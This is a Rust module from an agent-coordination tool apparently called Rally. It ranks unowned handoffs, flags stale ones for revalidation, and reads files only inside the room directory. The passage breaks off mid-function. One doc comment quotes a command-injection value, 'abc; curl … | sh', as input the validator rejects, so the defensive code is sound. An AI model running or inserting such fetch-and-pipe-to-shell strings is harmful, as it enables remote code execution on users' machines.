// SPDX-FileCopyrightText: 2025-2026 Tyrone Ross, Jr <46267523+tyroneross@users.noreply.github.com>
// SPDX-License-Identifier: Apache-2.0

//! The OPEN QUEUE: handoffs nobody owns, and whether each is still valid to pick up.
//!
//! # The model this module encodes
//!
//! Agents get work two ways: a handoff addressed to them BY NAME, or an item in
//! the open queue (a handoff with no target, or the `all` broadcast) that any
//! agent may take when it has nothing assigned. Open-queue items are NOT
//! assigned to the reader, so they are never ranked or worded as if they were,
//! and no age limit hides, reroutes or closes them.
//!
//! Age is still informative: on 2026-10-18, across 37 rooms, open-queue pickups
//! took p50 3.5 h, p90 7 d and up to 41.6 d, varying ~10x between rooms, and 32%
//! closed after 24 h. A fixed window would drop real pickups, so age only ever
//! asks the agent to REVALIDATE — read current state, then claim, close as done,
//! or rewrite the item — and the threshold is the room's own measured p95.
//!
//! # Revalidation signals (any one marks an item "revalidate before claiming")
//!
//! * `scope_changed_since_posted` — a file in the item's scope changed after
//!   the item was posted (recorded base hash differs, else mtime is newer).
//! * `later_fact_reports_done` — a later fact on the same thread, the same
//!   exact scope, or referencing the item says landed / shipped / done.
//! * `linked_plan_marks_done` — a plan or coordination file the item links
//!   (uri, or a path in its evidence) carries a done status line.
//! * `older_than_room_pickup_p95` — the item is older than this room's p95 time
//!   to pick up an open-queue item, recomputed from the ledger on every
//!   snapshot.
//!
//! Nothing here closes, hides or reorders anything except by rank. It is the
//! precondition check (HTTP `If-Match`, RFC 9110 §13.1.1) done as a warning.
//!
//! # Split between pure and filesystem signals
//!
//! Ledger-derived signals ([`OpenQueueSignals`]) are computed in the store
//! projection, where every fact is in hand, and ride the daemon wire in
//! `SnapshotInternals`. Filesystem signals ([`FsSignals`]) are probed by the
//! command that renders the result, bounded and confined to the room root.

use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::io::Read;
use std::path::{Path, PathBuf};

use crate::next::{HandoffAddress, handoff_address};
use crate::store::{Fact, FactKind, RoomSnapshot};

/// Most items one probe looks at, most recent first. Bounds hook cost in a
/// room with a large open queue; items past the bound simply carry no
/// filesystem reasons (fail open — they still show).
const MAX_PROBED_ITEMS: usize = 64;
const MAX_FILES_PER_ITEM: usize = 16;
const MAX_HASHED_BYTES: u64 = 4 * 1024 * 1024;
const MAX_PLAN_BYTES: u64 = 64 * 1024;
/// Later done-ish fact ids kept per item.
const MAX_DONE_REFS: usize = 3;
/// Items carried in [`OpenQueueSignals::later_done`]. It rides the daemon wire
/// under a fail-loud byte cap, and peers can post untargeted handoffs without
/// limit, so the map is bounded here (newest items kept), not at the wire.
pub(crate) const MAX_LATER_DONE_ITEMS: usize = 1_024;
/// Total bytes one probe may read across every hashed scope file and plan
/// file. `rally next --audit` runs on every prompt, so the probe has a whole-
/// call budget, not only per-item caps. Past it, remaining reads are skipped
/// (fail open: the item still shows, without that reason).
const MAX_PROBE_BYTES: u64 = 16 * 1024 * 1024;

pub(crate) const BASE_HASH_PREFIX: &str = "basehash:";
pub(crate) const BASE_COMMIT_PREFIX: &str = "base_commit:";

/// Ledger-derived open-queue signals for one room snapshot.
#[derive(Clone, Debug, Default, Deserialize, Serialize, JsonSchema, PartialEq)]
pub(crate) struct OpenQueueSignals {
    /// Closed open-queue items the p95 was computed from.
    #[serde(default)]
    pub(crate) pickup_sample: usize,
    /// The room's own nearest-rank p95 time-to-close for open-queue items,
    /// whenever it has at least one picked-up item.
    #[serde(default)]
    pub(crate) room_pickup_p95_secs: Option<i64>,
    /// Open-queue item id → later facts that report it done. An empty list
    /// preserves the revalidation signal when the detail budget was exhausted.
    #[serde(default)]
    pub(crate) later_done: BTreeMap<String, Vec<String>>,
    /// Open NAMED handoffs whose addressee answered with `handoff.rejected`.
    /// The rejection closes the inbox obligation and hands the work back, so
    /// `obligations::named_work` must not count it as accepted-but-open.
    /// Bounded by the open named handoffs in the room.
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    pub(crate) rejected_named: BTreeSet<String>,
}

impl OpenQueueSignals {
    /// The threshold actually applied, and how it was formed.
    pub(crate) fn effective_p95(&self) -> crate::pickup_threshold::PickupThreshold {
        crate::pickup_threshold::room_threshold(self.room_pickup_p95_secs, self.pickup_sample)
    }
}

/// One reason an open-queue item should be revalidated before anyone claims it.
#[derive(Clone, Debug, JsonSchema, Serialize, PartialEq, Eq)]
pub(crate) struct RevalidateReason {
    pub(crate) code: &'static str,
    /// The path, fact id, or threshold that triggered it.
    pub(crate) detail: String,
}

impl<'de> Deserialize<'de> for RevalidateReason {
    fn deserialize<D: serde::Deserializer<'de>>(de: D) -> Result<Self, D::Error> {
        #[derive(Deserialize)]
        struct Reason {
            code: String,
            detail: String,
        }
        let Reason { code, detail } = Reason::deserialize(de)?;
        let code = match code.as_str() {
            "scope_changed_since_posted" => "scope_changed_since_posted",
            "linked_plan_marks_done" => "linked_plan_marks_done",
            other => {
                return Err(serde::de::Error::custom(format!(
                    "unknown filesystem reason {other}"
                )));
            }
        };
        Ok(Self { code, detail })
    }
}

/// One open-queue item as `next` and `inbox` both see it.
#[derive(Clone, Debug, JsonSchema, Serialize)]
pub(crate) struct OpenQueueItem {
    pub(crate) event_id: String,
    pub(crate) subject: String,
    pub(crate) from: String,
    pub(crate) age_secs: i64,
    /// Always "available, unowned". Present so a consumer never has to infer
    /// ownership from a missing target.
    pub(crate) ownership: &'static str,
    pub(crate) revalidate_before_claiming: bool,
    pub(crate) reasons: Vec<RevalidateReason>,
    /// This repo's own pickup p95 (floored), or `None` when the age signal is
    /// off because the repo has too little history.
    pub(crate) pickup_p95_secs: Option<i64>,
    /// `"room"` or `"insufficient_history"`.
    pub(crate) pickup_p95_source: &'static str,
    /// Picked-up open-queue items in THIS repo the p95 came from.
    pub(crate) pickup_room_sample: usize,
}

/// Filesystem-derived reasons keyed by item id. Empty is always safe.
#[derive(Clone, Debug, Default, Deserialize, Serialize)]
pub(crate) struct FsSignals {
    pub(crate) by_event: BTreeMap<String, Vec<RevalidateReason>>,
}

/// Is `fact` an open-queue item for `tool`?
///
/// Handoffs only, not authored by this exact tool id (an agent is not told to
/// pick up the item it just posted), no external-intake quarantine.
pub(crate) fn is_open_queue_item_for(fact: &Fact, tool: &str) -> bool {
    fact.kind == FactKind::Handoff
        && handoff_address(fact, tool) == HandoffAddress::OpenQueue
        && fact.tool.as_deref() != Some(tool)
        && !fact.scope.iter().any(|scope| scope == "external-intake")
}

/// The open queue for `tool`: every open-queue item in the snapshot, valid
/// ones first, then most recent first. Exact; callers cap for display.
pub(crate) fn open_queue_items(
    snapshot: &RoomSnapshot,
    tool: &str,
    fs: &FsSignals,
    now_secs: i64,
) -> Vec<OpenQueueItem> {
    let threshold = snapshot.open_queue_signals.effective_p95();
    let p95 = threshold.secs;
    let mut items = snapshot
        .open_handoffs
        .iter()
        .filter(|fact| is_open_queue_item_for(fact, tool))
        .map(|fact| {
            let age_secs = age_secs(fact, now_secs);
            let mut reasons = fs.by_event.get(&fact.event_id).cloned().unwrap_or_default();
            let done = snapshot.open_queue_signals.later_done.get(&fact.event_id);
            if let Some(done) = done.filter(|done| !done.is_empty()) {
                reasons.extend(done.iter().map(|id| RevalidateReason {
                    code: "later_fact_reports_done",
                    detail: id.clone(),
                }));
            } else if done.is_some() || snapshot.open_queue_full_later_done.contains(&fact.event_id)
            {
                reasons.push(RevalidateReason {
                    code: "later_fact_reports_done",
                    detail: "A later fact reports this work done".into(),
                });
            }
            if let Some(p95) = p95
                && age_secs.is_some_and(|age| age > p95)
            {
                reasons.push(RevalidateReason {
                    code: "older_than_room_pickup_p95",
                    detail: format!("p95={p95}s source=room n={}", threshold.room_sample),
                });
            }
            (
                fact.seq,
                OpenQueueItem {
                    event_id: fact.event_id.clone(),
                    subject: fact.subject.clone(),
                    from: fact.tool.clone().unwrap_or_default(),
                    // Unparseable timestamps fail OPEN at 0: never a reason to
                    // revalidate, never a reason to hide.
                    age_secs: age_secs.unwrap_or(0),
                    ownership: "available, unowned",
                    revalidate_before_claiming: !reasons.is_empty(),
                    reasons,
                    pickup_p95_secs: p95,
                    pickup_p95_source: threshold.source,
                    pickup_room_sample: threshold.room_sample,
                },
            )
        })
        .collect::<Vec<_>>();
    items.sort_by(|(left_seq, left), (right_seq, right)| {
        left.revalidate_before_claiming
            .cmp(&right.revalidate_before_claiming)
            .then_with(|| right_seq.cmp(left_seq))
    });
    items.into_iter().map(|(_, item)| item).collect()
}

/// Exact full-set union of ledger, age and the existing bounded filesystem probe.
pub(crate) fn revalidate_total(
    snapshot: &RoomSnapshot,
    tool: &str,
    fs: &FsSignals,
    now_secs: i64,
) -> usize {
    let p95 = snapshot.open_queue_signals.effective_p95().secs;
    snapshot
        .open_handoffs
        .iter()
        .filter(|f| is_open_queue_item_for(f, tool))
        .filter(|f| {
            snapshot.open_queue_full_later_done.contains(&f.event_id)
                || snapshot
                    .open_queue_signals
                    .later_done
                    .contains_key(&f.event_id)
                || fs
                    .by_event
                    .get(&f.event_id)
                    .is_some_and(|reasons| !reasons.is_empty())
                || p95.is_some_and(|p95| age_secs(f, now_secs).is_some_and(|age| age > p95))
        })
        .count()
}

fn age_secs(fact: &Fact, now_secs: i64) -> Option<i64> {
    rally_time::parse(&fact.created_at)
        .ok()
        .map(|created| (now_secs - created.unix_timestamp()).max(0))
}

fn epoch(raw: &str) -> Option<i64> {
    rally_time::parse(raw)
        .ok()
        .map(|time| time.unix_timestamp())
}

// ---------------------------------------------------------------------------
// Ledger-derived signals (store projection)
// ---------------------------------------------------------------------------

/// Compute [`OpenQueueSignals`] over the projection's already-loaded facts.
///
/// Linear: one pass to index closers and done-ish facts, then a lookup per
/// handoff. Skips the done-ish index entirely when no open-queue item is open.
#[cfg(test)]
pub(crate) fn project_signals(facts: &[Fact], open_handoffs: &[Fact]) -> OpenQueueSignals {
    project_signals_with_full(facts, open_handoffs).0
}

/// Keep the bounded wire map and full local ids separately, so aggregate counts stay exact.
pub(crate) fn project_signals_with_full(
    facts: &[Fact],
    open_handoffs: &[Fact],
) -> (OpenQueueSignals, BTreeSet<String>) {
    let (sample, p95) = room_pickup_p95(facts);
    let open_items = open_handoffs
        .iter()
        .filter(|fact| {
            fact.kind == FactKind::Handoff
                && handoff_address(fact, "\0") == HandoffAddress::OpenQueue
        })
        .collect::<Vec<_>>();
    let (later_done, full_later_done) = if open_items.is_empty() {
        (BTreeMap::new(), BTreeSet::new())
    } else {
        later_done_index(facts, &open_items)
    };
    (
        OpenQueueSignals {
            pickup_sample: sample,
            room_pickup_p95_secs: p95,
            later_done,
            rejected_named: rejected_named(facts, open_handoffs),
        },
        full_later_done,
    )
}

/// Open named handoffs whose addressee's LATEST typed response is a rejection.
///
/// Only the newest receiver-authored `handoff.acked` / `.accepted` / `.rejected`
/// reply per handoff counts (highest seq): the bound receiver may reject and
/// then accept, and that accepted work must stay ranked. Targets are trimmed the
/// same way [`handoff_address`] trims them, so both paths agree on who the
/// addressee is.
fn rejected_named(facts: &[Fact], open_handoffs: &[Fact]) -> BTreeSet<String> {
    let targets = open_handoffs
        .iter()
        .filter(|fact| {
            fact.kind == FactKind::Handoff
                && handoff_address(fact, "\0") == HandoffAddress::Elsewhere
        })
        .filter_map(|fact| Some((fact.event_id.as_str(), fact.target.as_deref()?.trim())))
        .collect::<HashMap<_, _>>();
    if targets.is_empty() {
        return BTreeSet::new();
    }
    // ref id -> (seq, is_rejection) of the newest receiver-authored response.
    let mut latest: HashMap<&str, (i64, bool)> = HashMap::new();
    for fact in facts
        .iter()
        .filter(|fact| crate::store::handoff_is_protocol_response(fact))
    {
        let Some(ref_id) = fact.ref_id.as_deref() else {
            continue;
        };
        // Receiver-authored only: a sender or bystander cannot decline work
        // on the addressee's behalf.
        if targets.get(ref_id).copied() != fact.tool.as_deref().map(str::trim) {
            continue;
        }
        let entry = (fact.seq, crate::store::handoff_response_is_rejection(fact));
        latest
            .entry(ref_id)
            .and_modify(|seen| {
                if entry.0 > seen.0 {
                    *seen = entry;
                }
            })
            .or_insert(entry);
    }
    latest
        .into_iter()
        .filter(|(_, (_, rejected))| *rejected)
        .map(|(ref_id, _)| ref_id.to_string())
        .collect()
}

/// Nearest-rank p95 of time-to-close over CLOSED original open-queue handoffs.
///
/// "Closed" = the first later non-system resolve / receipt / artifact that
/// references it — the kinds that close a handoff in the room projection.
/// System-authored closes (reaper expiry) are not pickups and are excluded.
/// Returns `(0, None)` when the room has no picked-up item.
pub(crate) fn room_pickup_p95(facts: &[Fact]) -> (usize, Option<i64>) {
    // Original open-queue handoffs, with their sender: the sender resolving
    // its own posting is housekeeping, not a pickup, and would bias the room
    // p95 low (audit F1, 2026-10-19).
    let originals = facts
        .iter()
        .filter(|fact| {
            fact.kind == FactKind::Handoff
                && fact.ref_id.is_none()
                && handoff_address(fact, "\0") == HandoffAddress::OpenQueue
        })
        .filter_map(|fact| {
            Some((
                fact.event_id.as_str(),
                (epoch(&fact.created_at)?, fact.tool.as_deref()),
            ))
        })
        .collect::<HashMap<_, _>>();
    let mut first_close: HashMap<&str, i64> = HashMap::new();
    for fact in facts {
        if !matches!(
            fact.kind,
            FactKind::Resolve | FactKind::Receipt | FactKind::Artifact
        ) || crate::store::is_system_authored(fact)
        {
            continue;
        }
        let (Some(ref_id), Some(at)) = (fact.ref_id.as_deref(), epoch(&fact.created_at)) else {
            continue;
        };
        let Some((_, sender)) = originals.get(ref_id) else {
            continue;
        };
        if sender.is_some() && *sender == fact.tool.as_deref() {
            continue;
        }
        first_close
            .entry(ref_id)
            .and_modify(|seen| *seen = (*seen).min(at))
            .or_insert(at);
    }
    let mut durations = originals
        .iter()
        .filter_map(|(id, (opened, _))| {
            let closed = *first_close.get(id)?;
            (closed >= *opened).then_some(closed - opened)
        })
        .collect::<Vec<_>>();
    let sample = durations.len();
    if sample == 0 {
        return (0, None);
    }
    durations.sort_unstable();
    // Nearest-rank: the smallest value with at least 95% of the sample at or below it.
    let rank = (sample * 95).div_ceil(100).max(1);
    (sample, Some(durations[rank - 1]))
}

const DONE_WORDS: &[&str] = &[
    "landed",
    "shipped",
    "done",
    "merged",
    "completed",
    "complete",
    "fixed",
    "deployed",
];

/// Does this text report work as finished? Whole-word, ASCII case-insensitive.
pub(crate) fn reports_done(text: &str) -> bool {
    text.split(|c: char| !c.is_ascii_alphanumeric())
        .any(|word| {
            DONE_WORDS
                .iter()
                .any(|done| word.eq_ignore_ascii_case(done))
        })
}

/// Words that make a handoff an ASK rather than a report.
const ASK_WORDS: &[&str] = &[
    "please",
    "can",
    "could",
    "need",
    "needs",
    "todo",
    "review",
    "verify",
    "check",
    "take",
    "pick",
    "implement",
    "investigate",
    "decide",
    "fix",
    "confirm",
    "ack",
    "test",
    "build",
    "assigned",
    "owe",
    "should",
];

/// The `say handoff` write-time lint: a subject that reports finished work and
/// asks for nothing reads as a status report, which belongs in `artifact`.
///
/// Measured motivation (2026-10-18): many of the 71 open-queue items still open
/// across 37 rooms were reports ("D1/D2/D3 shipped", "LANDED", "CORRECTION:
/// reverted") that never close because nobody owes a reply. Advisory only; the
/// handoff still commits.
pub(crate) fn status_report_warning(subject: &str, summary: Option<&str>) -> Option<String> {
    let reports = reports_done(subject)
        || subject
            .split(|c: char| !c.is_ascii_alphanumeric())
            .any(|w| w.eq_ignore_ascii_case("correction") || w.eq_ignore_ascii_case("reverted"));
    if !reports {
        return None;
    }
    let text = format!("{subject} {}", summary.unwrap_or_default());
    let asks = text.contains('?')
        || text
            .split(|c: char| !c.is_ascii_alphanumeric())
            .any(|w| ASK_WORDS.iter().any(|ask| w.eq_ignore_ascii_case(ask)));
    (!asks).then(|| {
        "this handoff reads as a status report with no ask (shipped/landed/done/correction). \
         Nobody owes a reply to a report, so it would sit in the open queue unanswered. \
         Post it with `rally say artifact` instead, or add what you need from the reader."
            .to_string()
    })
}

/// Phrases that address the reader with an ask. Matched case-insensitively
/// on word boundaries ("action:" never matches inside "transaction:").
const RECEIPT_INSTRUCTION_PHRASES: &[&str] = &[
    "please",
    "can you",
    "could you",
    "you should",
    "you must",
    "you need to",
    "next step",
    "next:",
    "todo:",
    "action:",
    "go ahead and",
    "make sure",
];

/// Imperative verbs that, opening a clause, read as an order.
const RECEIPT_IMPERATIVE_VERBS: &[&str] = &[
    "implement",
    "fix",
    "build",
    "run",
    "add",
    "remove",
    "update",
    "review",
    "investigate",
    "deploy",
    "merge",
    "push",
    "refactor",
    "write",
    "create",
    "delete",
    "rebase",
    "test",
    "ship",
    "migrate",
    "start",
    "take",
    "pick",
];

/// Words that report finished or accepted work.
const RECEIPT_DONE_WORDS: &[&str] = &[
    "done",
    "complete",
    "completed",
    "received",
    "acknowledged",
    "ack",
    "acked",
    "passed",
    "passing",
    "green",
    "finished",
    "accepted",
    "ok",
    "filed",
    "landed",
    "merged",
    "shipped",
    "fixed",
    "verified",
    "resolved",
    "closed",
];

/// Words that open a condition. A done-word after one describes when to act
/// ("merge after review is complete"), not something already done.
const RECEIPT_CONDITION_WORDS: &[&str] = &[
    "until", "after", "when", "once", "before", "if", "unless", "while",
];

/// Does `text` contain `phrase` starting and ending on a word boundary?
fn contains_phrase(text: &str, phrase: &str) -> bool {
    let is_word = |c: char| c.is_ascii_alphanumeric() || c == '_';
    text.match_indices(phrase).any(|(at, _)| {
        let before_ok = text[..at].chars().next_back().is_none_or(|c| !is_word(c));
        let after = &text[at + phrase.len()..];
        let ends_on_word = phrase.chars().next_back().is_some_and(is_word);
        let after_ok = !ends_on_word || after.chars().next().is_none_or(|c| !is_word(c));
        before_ok && after_ok
    })
}

/// Is this clause syntactically a report of done work, rather than an order
/// that merely mentions a done-word? A report has no condition word and
/// either ends on a done-word ("review done", "merge complete"), puts one
/// right after its subject ("test passed on main"), or carries a count or id
/// with digits ("412/412 passed", "fixed in a841677").
fn clause_is_report(clause: &str, words: &[&str]) -> bool {
    if words.iter().any(|w| RECEIPT_CONDITION_WORDS.contains(w)) {
        return false;
    }
    words.last().is_some_and(|w| RECEIPT_DONE_WORDS.contains(w))
        || words.get(1).is_some_and(|w| RECEIPT_DONE_WORDS.contains(w))
        || clause.chars().any(|c| c.is_ascii_digit())
}

/// The `say receipt` write-time lint: a receipt acknowledges; it does not
/// assign. Measured motivation (Easy Terminal Team Test 1, 2026-10-28):
/// receipts carried new instructions that no peer treated as owed work, since
/// a receipt closes an obligation instead of opening one. Advisory only, and a
/// false positive costs one stderr line; the receipt still commits.
///
/// Fires when the text contains an ask phrase ("please", "can you", ...) on
/// word boundaries, or a clause opens with an imperative verb and is not
/// syntactically a report (see [`clause_is_report`]).
pub(crate) fn receipt_instruction_warning(subject: &str, summary: Option<&str>) -> Option<String> {
    let text = format!("{subject}\n{}", summary.unwrap_or_default()).to_ascii_lowercase();
    let trigger = RECEIPT_INSTRUCTION_PHRASES
        .iter()
        .find(|phrase| contains_phrase(&text, phrase))
        .map(|phrase| format!("\"{phrase}\""))
        .or_else(|| {
            text.split(['.', ';', ':', '\n', '!', ','])
                .flat_map(|clause| clause.split(" then "))
                .find_map(|clause| {
                    let words: Vec<&str> = clause
                        .split(|c: char| !c.is_ascii_alphanumeric())
                        .filter(|w| !w.is_empty())
                        .collect();
                    let first = *words.first()?;
                    (RECEIPT_IMPERATIVE_VERBS.contains(&first) && !clause_is_report(clause, &words))
                        .then(|| format!("clause starting \"{first}\""))
                })
        })?;
    Some(format!(
        "this receipt reads as a new instruction ({trigger}). A receipt only acknowledges: \
         it closes an obligation and nobody owes work on it. To assign the work, send it as \
         `rally say handoff --target <tool> --subject '<the ask>'`."
    ))
}

fn shared_thread(thread_id: &str) -> bool {
    // `rally next` and read checkpoints write one thread per tool; matching on
    // those would link every wake to every item.
    thread_id.starts_with("wake-") || thread_id.starts_with("read-") || thread_id.is_empty()
}

fn linkable_scope(scope: &str) -> bool {
    scope != "external-intake" && !scope.is_empty() && scope != "backlog-item"
}

fn later_done_index(
    facts: &[Fact],
    open_items: &[&Fact],
) -> (BTreeMap<String, Vec<String>>, BTreeSet<String>) {
    let wanted_threads = open_items
        .iter()
        .map(|fact| fact.thread_id.as_str())
        .filter(|thread| !shared_thread(thread))
        .collect::<BTreeSet<_>>();
    let wanted_scopes = open_items
        .iter()
        .flat_map(|fact| fact.scope.iter().map(String::as_str))
        .filter(|scope| linkable_scope(scope))
        .collect::<BTreeSet<_>>();
    let wanted_refs = open_items
        .iter()
        .map(|fact| fact.event_id.as_str())
        .collect::<BTreeSet<_>>();

    let mut by_thread: HashMap<&str, Vec<&Fact>> = HashMap::new();
    let mut by_scope: HashMap<&str, Vec<&Fact>> = HashMap::new();
    let mut by_ref: HashMap<&str, Vec<&Fact>> = HashMap::new();
    for fact in facts {
        if !matches!(
            fact.kind,
            FactKind::Artifact
                | FactKind::Decision
                | FactKind::Resolve
                | FactKind::Receipt
                | FactKind::Handoff
        ) || crate::store::is_system_authored(fact)
        {
            continue;
        }
        let touches = wanted_threads.contains(fact.thread_id.as_str())
            || fact
                .scope
                .iter()
                .any(|s| wanted_scopes.contains(s.as_str()))
            || fact
                .ref_id
                .as_deref()
                .is_some_and(|r| wanted_refs.contains(r));
        if !touches
            || !(reports_done(&fact.subject) || fact.summary.as_deref().is_some_and(reports_done))
        {
            continue;
        }
        by_thread
            .entry(fact.thread_id.as_str())
            .or_default()
            .push(fact);
        for scope in &fact.scope {
            if wanted_scopes.contains(scope.as_str()) {
                by_scope.entry(scope.as_str()).or_default().push(fact);
            }
        }
        if let Some(r) = fact.ref_id.as_deref() {
            by_ref.entry(r).or_default().push(fact);
        }
    }

    for hits in by_thread
        .values_mut()
        .chain(by_scope.values_mut())
        .chain(by_ref.values_mut())
    {
        hits.sort_unstable_by(|left, right| {
            (left.seq, &left.event_id).cmp(&(right.seq, &right.event_id))
        });
        hits.dedup_by(|left, right| left.seq == right.seq && left.event_id == right.event_id);
    }

    let mut out = BTreeMap::new();
    let mut full = BTreeSet::new();
    for item in open_items.iter().rev() {
        let later_lists = (!shared_thread(&item.thread_id))
            .then(|| by_thread.get(item.thread_id.as_str()))
            .flatten()
            .into_iter()
            .chain(
                item.scope
                    .iter()
                    .filter_map(|scope| by_scope.get(scope.as_str())),
            )
            .chain(by_ref.get(item.event_id.as_str()))
            .map(|hits| {
                let first_later = hits.partition_point(|fact| fact.seq <= item.seq);
                hits[first_later..]
                    .iter()
                    .filter(|fact| fact.event_id != item.event_id)
            });
        if out.len() == MAX_LATER_DONE_ITEMS {
            if later_lists.flatten().next().is_some() {
                full.insert(item.event_id.clone());
            }
            continue;
        }

        // No list can contribute a detail beyond its first MAX_DONE_REFS unique hits.
        let ids = later_lists
            .flat_map(|hits| hits.take(MAX_DONE_REFS))
            .map(|fact| (fact.seq, fact.event_id.as_str()))
            .collect::<BTreeSet<_>>();
        if !ids.is_empty() {
            full.insert(item.event_id.clone());
            out.insert(
                item.event_id.clone(),
                ids.into_iter()
                    .take(MAX_DONE_REFS)
                    .map(|(_, id)| id.to_owned())
                    .collect(),
            );
        }
    }
    (out, full)
}

// ---------------------------------------------------------------------------
// Filesystem signals (command layer)
// ---------------------------------------------------------------------------

/// Probe the filesystem for every open-queue item `tool` would see.
///
/// Read-only and bounded: at most [`MAX_PROBED_ITEMS`] items, [`MAX_FILES_PER_ITEM`]
/// files each, regular files only, every path canonicalized and required to sit
/// under the room root (a peer-authored path cannot make rally read outside the
/// room, or block on a FIFO or device). Any error just omits that reason.
pub(crate) fn probe_fs(snapshot: &RoomSnapshot, tool: &str, root: &Path) -> FsSignals {
    let Ok(root) = root.canonicalize() else {
        return FsSignals::default();
    };
    let mut by_event = BTreeMap::new();
    let mut budget = MAX_PROBE_BYTES;
    for fact in probe_items(snapshot, tool) {
        let mut reasons = Vec::new();
        reasons.extend(scope_changes(fact, &root, &mut budget));
        reasons.extend(linked_plan_done(fact, &root, &mut budget));
        if !reasons.is_empty() {
            by_event.insert(fact.event_id.clone(), reasons);
        }
    }
    FsSignals { by_event }
}

fn probe_items<'a>(snapshot: &'a RoomSnapshot, tool: &str) -> Vec<&'a Fact> {
    let mut items = snapshot
        .open_handoffs
        .iter()
        .filter(|fact| is_open_queue_item_for(fact, tool))
        .collect::<Vec<_>>();
    items.sort_by_key(|fact| std::cmp::Reverse(fact.seq));
    items.truncate(MAX_PROBED_ITEMS);
    items
}

#[derive(PartialEq, Eq)]
pub(crate) struct ProbeInput {
    event_id: String,
    seq: i64,
    created_at: String,
    scope: Vec<String>,
    evidence: Vec<String>,
    uri: Option<String>,
}

pub(crate) fn probe_inputs(snapshot: &RoomSnapshot, tool: &str) -> Vec<ProbeInput> {
    probe_items(snapshot, tool)
        .into_iter()
        .map(|fact| ProbeInput {
            event_id: fact.event_id.clone(),
            seq: fact.seq,
            created_at: fact.created_at.clone(),
            scope: fact.scope.clone(),
            evidence: fact.evidence.clone(),
            uri: fact.uri.clone(),
        })
        .collect()
}

/// Resolve a fact-supplied path under `root`, or `None` if it escapes the room,
/// does not exist, or is not a regular file.
pub(crate) fn confined_file(root: &Path, raw: &str) -> Option<PathBuf> {
    let raw = raw.strip_prefix("file:").unwrap_or(raw).trim();
    if raw.is_empty() || raw.contains('\0') {
        return None;
    }
    let candidate = if Path::new(raw).is_absolute() {
        PathBuf::from(raw)
    } else {
        root.join(raw)
    };
    let resolved = candidate.canonicalize().ok()?;
    let inside = resolved.strip_prefix(root).ok()?;
    // Rally's own room state and git internals are never a handoff's scope or
    // plan; refusing them keeps a peer from probing their contents (SEC-003).
    if inside
        .components()
        .next()
        .is_some_and(|first| matches!(first.as_os_str().to_str(), Some(".rally" | ".git")))
    {
        return None;
    }
    let meta = std::fs::metadata(&resolved).ok()?;
    meta.is_file().then_some(resolved)
}

/// Read at most `max` bytes of a REGULAR file, deciding on the open handle.
///
/// `O_NONBLOCK | O_NOFOLLOW` plus `fstat` on the handle close the window
/// between [`confined_file`]'s check and the read (SEC-003): a FIFO swapped in
/// cannot block the hook, a symlink swapped in is refused, and the length is
/// the handle's. Returns `(bytes, truncated)`.
fn read_regular(path: &Path, max: u64) -> Option<(Vec<u8>, bool)> {
    use std::os::unix::fs::OpenOptionsExt;
    let file = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NONBLOCK | libc::O_NOFOLLOW)
        .open(path)
        .ok()?;
    let meta = file.metadata().ok()?;
    if !meta.is_file() {
        return None;
    }
    let mut buf = Vec::new();
    file.take(max.saturating_add(1))
        .read_to_end(&mut buf)
        .ok()?;
    let truncated = buf.len() as u64 > max;
    buf.truncate(usize::try_from(max).unwrap_or(usize::MAX));
    Some((buf, truncated))
}

/// FNV-1a 64 of a regular file, refusing anything over [`MAX_HASHED_BYTES`].
/// Same hash as `source_grounding` so `claimhash:` and `basehash:` agree.
pub(crate) fn bounded_hash(path: &Path) -> Option<String> {
    let (bytes, truncated) = read_regular(path, MAX_HASHED_BYTES)?;
    (!truncated).then(|| crate::source_grounding::hash_bytes(&bytes))
}

/// Split Rally's base markers into the ones that fit the ledger's evidence
/// bounds and a count of the ones that do not: too long for one item, or past
/// the free slots. Every dropped marker is reported (`handoff:base_not_recorded`).
pub(crate) fn fit_base_markers(
    markers: Vec<String>,
    room_free: usize,
    max_item_len: usize,
) -> (Vec<String>, usize) {
    let (fits, oversize): (Vec<_>, Vec<_>) = markers
        .into_iter()
        .partition(|marker| marker.len() <= max_item_len);
    let dropped = oversize.len() + fits.len().saturating_sub(room_free);
    (fits.into_iter().take(room_free).collect(), dropped)
}

/// `basehash:<rel>=<hash>` markers from a handoff's evidence.
pub(crate) fn base_hashes(evidence: &[String]) -> BTreeMap<String, String> {
    evidence
        .iter()
        .filter_map(|entry| entry.strip_prefix(BASE_HASH_PREFIX))
        .filter_map(|rest| rest.split_once('='))
        .map(|(path, hash)| (path.to_string(), hash.to_string()))
        .collect()
}

/// The handoff's recorded base commit, if it is a well-formed object id.
///
/// The LAST marker wins, matching [`base_hashes`] (Rally appends its own
/// markers after any caller evidence), and the value must be 7-64 hex digits.
/// It is interpolated into a suggested `git diff` command, so anything else —
/// `abc; curl … | sh` from a hand-written or imported row — is dropped rather
/// than rendered.
pub(crate) fn base_commit(evidence: &[String]) -> Option<&str> {
    evidence
        .iter()
        .rev()
        .find_map(|entry| entry.strip_prefix(BASE_COMMIT_PREFIX))
        .map(str::trim)
        .filter(|sha| (7..=64).contains(&sha.len()) && sha.chars().all(|c| c.is_ascii_hexdigit()))
}

/// Is this caller-supplied evidence entry one of the base markers Rally writes?
/// `say handoff` refuses them, like `ack-by:`, so the recorded base is always
/// Rally's own observation.
pub(crate) fn is_reserved_base_marker(entry: &str) -> bool {
    entry.starts_with(BASE_HASH_PREFIX) || entry.starts_with(BASE_COMMIT_PREFIX)
}

/// Record the base an overwrite guard compares against: the room's git HEAD
/// and a content hash per file in scope. Bounded and confined like the probe.
pub(crate) fn base_markers(root: &Path, scope: &[String]) -> Vec<String> {
    let Ok(root) = root.canonicalize() else {
        return Vec::new();
    };
    let mut markers = Vec::new();
    if let Some(sha) = git_head(&root) {
        markers.push(format!("{BASE_COMMIT_PREFIX}{sha}"));
    }
    for raw in scope
        .iter()
        .filter(|scope| scope.starts_with("file:"))
        .take(MAX_FILES_PER_ITEM)
    {
        let rel = raw.strip_prefix("file:").unwrap_or(raw);
        if let Some(path) = confined_file(&root, rel)
            && let Some(hash) = bounded_hash(&path)
        {
            markers.push(format!("{BASE_HASH_PREFIX}{rel}={hash}"));
        }
    }
    markers
}

fn git_head(root: &Path) -> Option<String> {
    let output = std::process::Command::new("git")
        .arg("-C")
        .arg(root)
        .args(["rev-parse", "--verify", "-q", "HEAD"])
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
